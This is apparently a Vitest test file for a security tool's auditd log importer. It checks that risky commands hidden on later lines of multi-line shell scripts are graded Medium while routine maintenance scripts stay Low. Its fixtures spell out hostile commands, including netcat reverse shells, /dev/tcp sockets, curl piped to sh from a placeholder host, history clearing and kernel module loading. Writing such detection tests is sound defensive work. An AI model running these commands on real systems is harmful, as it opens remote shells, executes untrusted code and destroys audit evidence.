import { describe, it, expect } from "vitest";
import { parseAuditdLog } from "../../src/analysis/auditdImport.js";

// The Azure Linux collector writes an argument with line breaks as $'...\n...'. Each command rule reads
// the script that text stands for (#4289), and a line break counts as `; ` does.

const P = "192.0.2.10";
const U = "http://192.0.2.7/x";

function auoms(cmdline: string) {
  return parseAuditdLog(
    `type=AUOMS_EXECVE audit(1764928800.123:7001): SchemaVersion="1" syscall=execve success=yes exit=0 pid=10 user=root uid=0 comm="sh" exe="/bin/sh" cmdline="${cmdline}" redactors= containerid=`,
  ).events[0];
}

const written = (lines: string[]) => auoms(`sh -c $'${lines.join("\\n")}'`);
// The collector writes a script of one line in double quotes.
const oneLine = (lines: string[]) => auoms(`sh -c "${lines.join("; ")}"`);
const grade = (e: ReturnType<typeof auoms>) => `${e.severity} ${[...(e.mitreTechniques ?? [])].sort()}`;

describe("a command on a later line of a collector script (#4289)", () => {
  it.each([
    [["echo hi", `nc -e /bin/sh ${P} 4444`]],
    [["set -e", `nc ${P} 4444 -e /bin/sh`]],
    [["echo hi", `\\tnc -e /bin/sh ${P} 4444`]],
    [["echo don\\'t", `nc -e /bin/sh ${P} 4444`]],
    [["echo hi", `nc ${P} 4444 \\\\`, "-e /bin/sh"]],
    [["echo hi", "bash -i"]],
    [["echo hi", "bash\\t-i"]],
    [["echo hi", `exec 3<>/dev/tcp/${P}/4444`]],
    [["echo hi", "crontab -r"]],
    [["echo hi", "systemctl enable x.service"]],
    [["echo hi", `curl ${U} | sh`]],
    [["echo hi", `curl ${U} |`, "sh"]],
    [["echo hi", `curl ${U} \\\\`, "| sh"]],
    [["echo hi", "insmod /tmp/x.ko"]],
    [["echo hi", "nmap -sV 192.0.2.0/24"]],
    [["echo hi", "history -c"]],
  ])("grades %j Medium", (lines) => {
    expect(written(lines).severity).toBe("Medium");
  });

  it.each([[["set -e", `nc -z db01 5432`, "echo -e ok"]], [[`nc -z db01 5432`, "echo -e ok"]]])(
    "does not read the -e of another line as an option of nc: %j",
    (lines) => {
      expect(written(lines).mitreTechniques).not.toContain("T1571");
    },
  );

  it.each([
    [["set -e", "apt-get update", "apt-get -y upgrade", "apt-get -y autoremove"]],
    [
      [
        "cd /var/log/app",
        "mv app.log app.log.1",
        "gzip -f app.log.1",
        "find . -name *.gz -mtime +14 -delete",
      ],
    ],
    [["curl -fsS http://127.0.0.1:8080/health || exit 1", "echo -e ok"]],
    [["curl -fsS http://127.0.0.1:8080/health", "sh /opt/app/report.sh"]],
    [["which bash", "-i"]],
    [["which systemctl", "enable-logging"]],
    [["echo cleared the history", "-c"]],
    [["crontab -l"]],
    [["echo bash is the shell", "uptime"]],
    [["echo edit the crontab by hand", "uptime"]],
    [["echo curl or wget is needed", "sh -n deploy.sh"]],
  ])("grades %j as on one line", (lines) => {
    const padded = ["true", ...lines];
    expect(grade(written(padded))).toBe(grade(oneLine(padded)));
  });

  it.each([
    [["set -e", "apt-get update", "apt-get -y upgrade"]],
    [["curl -fsS http://127.0.0.1:8080/health || exit 1", "echo -e ok"]],
    [["which bash", "-i"]],
    [["echo bash is the shell", "uptime"]],
  ])("leaves the ordinary script %j Low", (lines) => {
    expect(written(lines).severity).toBe("Low");
  });

  it("keeps the row text and grouping as the record has them", () => {
    const cmdline = `sh -c $'echo hi\\nbash -i'`;
    expect(auoms(cmdline).description).toBe(
      `auditd Command executed (AUOMS_EXECVE) — acct=root | cmd=${cmdline}`,
    );
  });

  it("does not read a backslash-n of a Windows path as a line break", () => {
    for (const cmdline of [
      `cmd /c C:\\tools\\nc.exe ${P} 4444 -e cmd.exe`,
      `sh -c $'C:\\\\tools\\\\nc.exe ${P} 4444 -e cmd.exe'`,
    ])
      expect(auoms(cmdline).mitreTechniques).toContain("T1571");
  });

  it.each([
    ["repeated openings", " $'a".repeat(50_000)],
    ["a run of backslashes", `$'${"\\".repeat(200_000)}`],
    ["repeated escaped quotes", " $'\\'".repeat(40_000)],
    ["many lines", `sh -c $'${"a |\\n".repeat(40_000)}'`],
  ])("reads a long command with %s in linear time", (_name, cmdline) => {
    const start = performance.now();
    auoms(cmdline);
    expect(performance.now() - start).toBeLessThan(5000);
  });
});
